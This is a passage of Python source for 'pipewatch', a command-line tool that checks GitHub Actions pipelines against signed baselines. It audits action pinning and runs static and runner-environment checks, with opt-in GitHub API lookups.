    read, echoed or logged by pipewatch.
    """
    target = Path(args.file)
    key = (args.key or os.environ.get("PIPEWATCH_SIGNING_KEY")
           or str(Path.home() / ".ssh" / "id_ed25519"))
    key_path = Path(key).expanduser()
    try:
        key_st = key_path.lstat()
    except OSError:
        _die(f"signing key {key_path} does not exist "
             "(pass --key or set PIPEWATCH_SIGNING_KEY)")
    if not stat.S_ISREG(key_st.st_mode):
        _die(f"signing key {key_path} is not a regular file")
    raw = _read_bounded_regular(target, _MAX_PIPELINE_BYTES, "file to sign")
    exe = _ssh_keygen_path()
    tmpdir = tempfile.mkdtemp(prefix="pipewatch-sign-")
    try:
        tmp = Path(tmpdir) / target.name
        tmp.write_bytes(raw)
        try:
            r = subprocess.run(
                [exe, "-Y", "sign", "-f", str(key_path),
                 "-n", _SIGN_NAMESPACE, str(tmp)],
                capture_output=True, stdin=subprocess.DEVNULL, timeout=60,
            )
        except (OSError, subprocess.SubprocessError) as e:
            _die(f"could not run ssh-keygen: {e}")
        sig_tmp = Path(str(tmp) + ".sig")
        if r.returncode != 0 or not sig_tmp.exists():
            detail = (r.stderr or r.stdout or b"").decode(
                "utf-8", "replace").strip()
            _die(f"ssh-keygen could not sign {target}: "
                 f"{detail[:300] or 'no signature produced'}")
        sig = _read_bounded_regular(
            sig_tmp, _MAX_SIGNATURE_BYTES, "generated signature")
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)
    sig_path = target.with_name(target.name + ".sig")
    try:
        _atomic_write_text(sig_path, sig.decode("utf-8"))
    except (OSError, UnicodeDecodeError) as e:
        _die(f"cannot write signature {sig_path}: {e}")
    print(f"signature → {sig_path}")


def cmd_scan(args):
    _reset_read_cache()
    repo = _repo(args.repo)
    commit = _resolve_baseline(
        repo, args.baseline, args.json, args.fail_on,
        allowed_signers=getattr(args, "allowed_signers", None),
        signer_identity=getattr(args, "signer_identity", None),
        require_signature=getattr(args, "require_signature", False),
    )
    diffs = diff_pipeline_files(repo, commit)
    steps = diff_fingerprints(repo, commit)
    refused = _findings_from_refused_files(repo)
    explained = frozenset({c.path for c in steps} | {f["location"] for f in refused})
    findings = (_findings_from_steps(steps)
                + _findings_from_diffs(diffs, explained)
                + refused)
    _emit(build_report(findings, repo, commit), args.json, args.verbose)
    _exit_for_findings(findings, args.fail_on)


def _run_verify_shas(repo: Path, token: Optional[str], lookup=None,
                     skip_keys=frozenset()) -> list[dict]:
    """Lazy-import the network-isolated verify module only when
    --verify-shas is actually requested (pipewatch.py itself must have
    zero network-capable imports — this keeps it that way at both the
    static-grep and the "only imported when opted into" level). Fails
    loudly on VerifyNetworkError rather than letting a network problem
    masquerade as a clean scan. A checkout without pipewatch_verify.py is a
    clean tool error (exit 2), never a traceback.

    `lookup` is the bounded session shared with the impostor check (one
    query per pin); `skip_keys` are pins the impostor check already reported
    as HIGH, so one problem never produces two findings.
    """
    try:
        from pipewatch_verify import verify_pinned_shas, VerifyNetworkError
    except ImportError:
        _die("--verify-shas requires pipewatch_verify.py next to pipewatch.py")
    try:
        return verify_pinned_shas(
            repo, find_pipeline_files, _is_sha_pinned, _finding,
            token=token, _version=__version__,
            read_file=_read_pipeline_file, load_yaml=_load_yaml,
            lookup=lookup, skip_keys=skip_keys,
        )
    except VerifyNetworkError as e:
        _die(f"--verify-shas could not reach GitHub's API: {e}")


def _commit_lookup(token: Optional[str]):
    """One bounded lookup session shared by the PW-IMP and PW-SHA checks.

    Returns None when pipewatch_verify.py is absent; callers degrade to a
    warning (or, for --verify-shas, the existing clean tool error).
    """
    try:
        from pipewatch_verify import CommitLookup
    except ImportError:
        return None
    return CommitLookup(token=token, version=__version__)


def _run_impostor_commits(refs, lookup) -> tuple[list[dict], list[str]]:
    """Lazy-import the network module for the opt-in impostor-commit check.

    Same isolation as --verify-shas: nothing network-capable is imported
    unless --token or --verify-shas was passed. The check is additive --
    API/network failures come back as report warnings, never a hard error --
    and the token only ever travels in the request header, never into a
    finding or warning.
    """
    try:
        from pipewatch_verify import verify_impostor_commits
    except ImportError:
        return [], ["impostor-commit check skipped: pipewatch_verify.py is not available"]
    return verify_impostor_commits(refs, _finding, lookup=lookup)


def _merge_warnings(warnings: list[str], extra: list[str]) -> None:
    for message in extra:
        if message not in warnings:
            warnings.append(message)


def _audit_uses(repo: Path, *, token: Optional[str], verify_shas: bool = False,
                verify_token: Optional[str] = None) -> tuple[list[dict], list[str]]:
    """Pin audit + action intelligence + ref confusion, deduplicated.

    A ref that produced an action-intelligence finding (PW-ACT-*) does not
    also produce the generic mutable-pin finding (PW-PIN-*): the ACT finding
    carries the pin state in its evidence, so the same ref is reported once.
    The offline ref-confusion check (PW-CONF-*) and the opt-in network
    impostor check (PW-IMP-*) are distinct facts and are kept alongside ACT.

    When --verify-shas runs too, PW-IMP and PW-SHA share one bounded lookup
    session: a pin is queried once, and a pin already reported as an impostor
    is not reported again as PW-SHA (one HIGH per problem).

    The network checks only run when --token or --verify-shas was passed
    explicitly (an ambient GITHUB_TOKEN alone never triggers them).
    Returns (findings, warnings).
    """
    refs = collect_action_refs(repo)
    pinning = audit_pinning(repo)
    intel = audit_action_intel(repo, token=token)
    pinning = [p for p in pinning if p.uses_ref not in intel.flagged_refs]
    findings = (intel.findings + audit_ref_confusion(refs)
                + _findings_from_pinning(pinning))
    warnings = list(intel.warnings)
    lookup = None
    if token is not None or verify_shas:
        lookup = _commit_lookup(token or verify_token)
        if lookup is None:
            warnings.append("impostor-commit check skipped: "
                            "pipewatch_verify.py is not available")
        else:
            impostor, impostor_warnings = _run_impostor_commits(refs, lookup)
            findings += impostor
            _merge_warnings(warnings, impostor_warnings)
    if verify_shas:
        findings += _run_verify_shas(
            repo, verify_token, lookup=lookup,
            skip_keys=(lookup.missing if lookup is not None else frozenset()))
    if lookup is not None:
        _merge_warnings(warnings, lookup.warnings)
    return findings, warnings


def cmd_pin_audit(args):
    _reset_read_cache()
    repo = _repo(args.repo)
    findings, warnings = _audit_uses(
        repo,
        token=getattr(args, "token", None),
        verify_shas=args.verify_shas,
        verify_token=(getattr(args, "token", None)
                      or os.environ.get("GITHUB_TOKEN")),
    )
    findings += _findings_from_refused_files(repo)
    _emit(build_report(findings, repo, None, warnings), args.json, args.verbose)
    _exit_for_findings(findings, args.fail_on)


def cmd_static(args):
    _reset_read_cache()
    repo = _repo(args.repo)
    warnings: list[str] = []
    findings = static_analysis(
        repo, shellcheck=_shellcheck_requested(getattr(args, "shellcheck", False)),
        warnings=warnings,
    ) + _findings_from_refused_files(repo)
    _emit(build_report(findings, repo, None, warnings), args.json, args.verbose)
    _exit_for_findings(findings, args.fail_on)


def cmd_snapshot(args):
    out = Path(args.output)
    snap = capture_snapshot(_snapshot_salt(out))
    try:
        save_snapshot(snap, out)
    except OSError as e:
        _die(f"cannot write snapshot to {args.output}: {e.strerror or e}")
    print(f"snapshot → {args.output}")


def cmd_env_diff(args):
    base_snap = load_snapshot(Path(args.baseline_snapshot))
    if args.current_snapshot:
        cur_snap = load_snapshot(Path(args.current_snapshot))
    else:
        cur_snap = capture_snapshot(base_snap.salt)
    env_diff = diff_snapshots(base_snap, cur_snap)
    findings = _findings_from_env(env_diff)
    report = build_report(findings, args.repo or ".", None)
    if env_diff.warnings:
        report["warnings"] = env_diff.warnings
    _emit(report, args.json, args.verbose)
    _exit_for_findings(findings, args.fail_on)


def cmd_audit(args):
    """Full audit: scan + pin-audit + static analysis."""
    _reset_read_cache()
    repo = _repo(args.repo)
    commit = _resolve_baseline(
        repo, args.baseline, args.json, args.fail_on,
        allowed_signers=getattr(args, "allowed_signers", None),
        signer_identity=getattr(args, "signer_identity", None),
        require_signature=getattr(args, "require_signature", False),
    )

    diffs = diff_pipeline_files(repo, commit)
    steps = diff_fingerprints(repo, commit)
    refs = collect_action_refs(repo)
    pinning = audit_pinning(repo)
    intel = audit_action_intel(repo, token=getattr(args, "token", None))
    confusion = audit_ref_confusion(refs)

    warnings = list(intel.warnings)
    static_findings = static_analysis(
        repo, shellcheck=_shellcheck_requested(getattr(args, "shellcheck", False)),
        warnings=warnings,
    )
    impostor: list[dict] = []
    lookup = None
    if args.token is not None or args.verify_shas:
        lookup = _commit_lookup(args.token or os.environ.get("GITHUB_TOKEN"))
        if lookup is None:
            warnings.append("impostor-commit check skipped: "
                            "pipewatch_verify.py is not available")
        else:
            impostor, impostor_warnings = _run_impostor_commits(refs, lookup)
            _merge_warnings(warnings, impostor_warnings)

    kept_pinning = [p for p in pinning if p.uses_ref not in intel.flagged_refs]
    specific_findings = (
        _findings_from_steps(steps)
        + intel.findings
        + confusion
        + impostor
        + _findings_from_pinning(kept_pinning)
        + static_findings
    )
    verify_findings: list[dict] = []
    if args.verify_shas:
        verify_findings = _run_verify_shas(
            repo, args.token or os.environ.get("GITHUB_TOKEN"),
            lookup=lookup,
            skip_keys=(lookup.missing if lookup is not None else frozenset()))
        specific_findings += verify_findings
    if lookup is not None:
        _merge_warnings(warnings, lookup.warnings)

    # "files already explained" for the pipeline-file-change fallback:
    # built from raw per-detector results, NOT from other findings'
    # `location` text — the pinning finding's location is a grouped,
    # truncated (max-5) comma-list and would silently under-count files
    # 6+ if used here. static_findings' locations are reliably either a
    # bare path or "path::job[::step[n]]", so splitting on "::" is safe
    # for those specifically (this tool's own format, not a cross-tool
    # parse of the opaque `location` field the shared schema warns against).
    # Coverage-gap findings count too: pipeline-file-change is fallback-only
    # and must not double-count a file already reported as not analyzed.
    refused = _findings_from_refused_files(repo)
    explained = frozenset(
        {c.path for c in steps}
        | {p.path for p in pinning}
        | intel.flagged_paths
        | {f["location"].split("::", 1)[0] for f in confusion + impostor}
        | {f["location"].split("::", 1)[0] for f in static_findings}
        | {f["location"].split("::", 1)[0] for f in verify_findings}
        | {f["location"] for f in refused}
    )
    findings = specific_findings + _findings_from_diffs(diffs, explained) + refused

    _emit(build_report(findings, repo, commit, warnings),
          args.json, args.verbose)
    _exit_for_findings(findings, args.fail_on)


def cmd_init_runner(args):
    """Print a ready-to-paste GitHub Actions step block for runner environment monitoring."""
    snap = args.snapshot_path or ".pipewatch_env_snapshot.json"
    print(f"""
# Paste this into any job you want to monitor.
# Requires pipewatch to be installed in the runner environment.

      - name: Restore pipewatch snapshot
        uses: actions/cache@<sha>  # pin this
        with:
          path: {snap}
          key: pipewatch-env-${{{{ runner.os }}}}-${{{{ github.ref }}}}
          restore-keys: pipewatch-env-${{{{ runner.os }}}}-

      - name: pipewatch — runner environment check
        run: |
          pipewatch snapshot --output /tmp/pw_snap_current.json
          if [ -f "{snap}" ]; then
            pipewatch env-diff "{snap}" \\
              --current-snapshot /tmp/pw_snap_current.json \\
              --json >> $GITHUB_STEP_SUMMARY || true
          fi
          cp /tmp/pw_snap_current.json "{snap}"
""".strip())


def main():
    p = argparse.ArgumentParser(prog="pipewatch", description="CI/CD pipeline integrity monitor")
    p.add_argument("--version", action="version", version=f"pipewatch {__version__}")
    sub = p.add_subparsers(dest="command", required=True)

    def add(name, help_):
        return sub.add_parser(name, help=help_, description=help_)

    def _repo_args(s, *, baseline_flag=False, sha_verify=False):
        """Add repo positional + --repo flag (positional wins if given)."""
        s.add_argument("repo_pos", nargs="?", default=None, metavar="REPO",
                       help="Repository path (positional shorthand for --repo)")
        s.add_argument("--repo", default=".", metavar="PATH")
        if baseline_flag:
            s.add_argument("--baseline", metavar="SHA")
        if sha_verify:
            s.add_argument("--verify-shas", action="store_true",
                           help="Verify pinned SHAs exist via GitHub API.")
            s.add_argument("--token", metavar="TOKEN",
                           help="GitHub PAT (or set GITHUB_TOKEN for --verify-shas). "
                                "A token also enables the archived-action and "
                                "impostor-commit API checks.")

    def _output_args(s):
        s.add_argument("--verbose", "-v", action="store_true")
        s.add_argument("--json", action="store_true")
        s.add_argument("--fail-on", choices=_FAIL_ON_CHOICES, default="info",
                       type=str.lower, metavar="SEV",
                       help="Lowest severity that exits 1 (default: info = any finding; "
                            "none = never fail on findings). Tool errors always exit 2.")

    def _signature_args(s):
        """Baseline Ed25519 options (accepted wherever a baseline may load)."""
        s.add_argument("--allowed-signers", metavar="PATH",
                       help="allowed_signers anchor for the baseline's Ed25519 "
                            "signature (also PIPEWATCH_ALLOWED_SIGNERS; defaults "
                            "to .github/allowed_signers when it exists).")
        s.add_argument("--signer-identity", metavar="PRINCIPAL",
                       help="Principal to verify the signature against "
                            "(default: first principal in the anchor).")
        s.add_argument("--require-signature", action="store_true",
                       help="Refuse an unsigned baseline when an allowed-signers "
                            "anchor is configured.")

    def _resolve_repo(args) -> str:
        return args.repo_pos if args.repo_pos else args.repo

    # Patch cmd functions to resolve positional before calling _repo()
    _orig_scan = cmd_scan
    def cmd_scan_w(args):
        args.repo = _resolve_repo(args); _orig_scan(args)

    _orig_pin = cmd_pin_audit
    def cmd_pin_w(args):
        args.repo = _resolve_repo(args); _orig_pin(args)

    _orig_static = cmd_static
    def cmd_static_w(args):
        args.repo = _resolve_repo(args); _orig_static(args)

    _orig_audit = cmd_audit
    def cmd_audit_w(args):
        args.repo = _resolve_repo(args); _orig_audit(args)

    _orig_baseline = cmd_baseline
    def cmd_baseline_w(args):
        args.repo = _resolve_repo(args); _orig_baseline(args)

    s = add("baseline", "Record current (or specified) commit as known-good baseline.")
    _repo_args(s); s.add_argument("--commit", metavar="SHA")
    s.set_defaults(func=cmd_baseline_w)

    s = add("scan", "Diff pipeline files and step fingerprints against baseline.")
    _repo_args(s, baseline_flag=True)
    _output_args(s)
    _signature_args(s)
    s.set_defaults(func=cmd_scan_w)

    s = add("pin-audit", "Flag uses: references not pinned to a commit SHA.")
    _repo_args(s, sha_verify=True)
    _output_args(s)
    _signature_args(s)
    s.set_defaults(func=cmd_pin_w)

    s = add("static", "Static analysis: pull_request_target misuse, script injection, permissions, secret exposure, unsound if: conditions, self-hosted runners, workflow_run chains, checkout credential leakage, cache poisoning, shell hygiene.")
    _repo_args(s)
    _output_args(s)
    _signature_args(s)
    s.add_argument("--shellcheck", action="store_true",
                   help="Also run the optional shellcheck backend over run: "
                        "blocks (bounded; also PIPEWATCH_SHELLCHECK=1).")
    s.set_defaults(func=cmd_static_w)

    s = add("sign", "Create a detached Ed25519 signature for a file (ssh-keygen).")
    s.add_argument("file", metavar="FILE")
    s.add_argument("--key", metavar="PATH",
                   help="Signing key (default: PIPEWATCH_SIGNING_KEY or "
                        "~/.ssh/id_ed25519). The key is never printed.")
    s.set_defaults(func=cmd_sign)

    s = add("snapshot", "Capture runner environment to JSON.")
    s.add_argument("--output", default=_SNAPSHOT_FILE, metavar="FILE")
    s.set_defaults(func=cmd_snapshot)

    s = add("env-diff", "Diff two runner environment snapshots.")
    s.add_argument("baseline_snapshot"); s.add_argument("--current-snapshot", metavar="FILE")
    s.add_argument("--repo", default=".")
    _output_args(s)
    _signature_args(s)
    s.set_defaults(func=cmd_env_diff)

    s = add("audit", "Full audit: scan + pin-audit + static analysis combined.")
    _repo_args(s, baseline_flag=True, sha_verify=True)
    _output_args(s)
    _signature_args(s)
    s.add_argument("--shellcheck", action="store_true",
                   help="Also run the optional shellcheck backend over run: "
                        "blocks (bounded; also PIPEWATCH_SHELLCHECK=1).")
    s.set_defaults(func=cmd_audit_w)

    s = add("init-runner", "Print a GitHub Actions step block for runner environment monitoring.")
    s.add_argument("--snapshot-path", metavar="PATH")
    s.set_defaults(func=cmd_init_runner)

    args = p.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()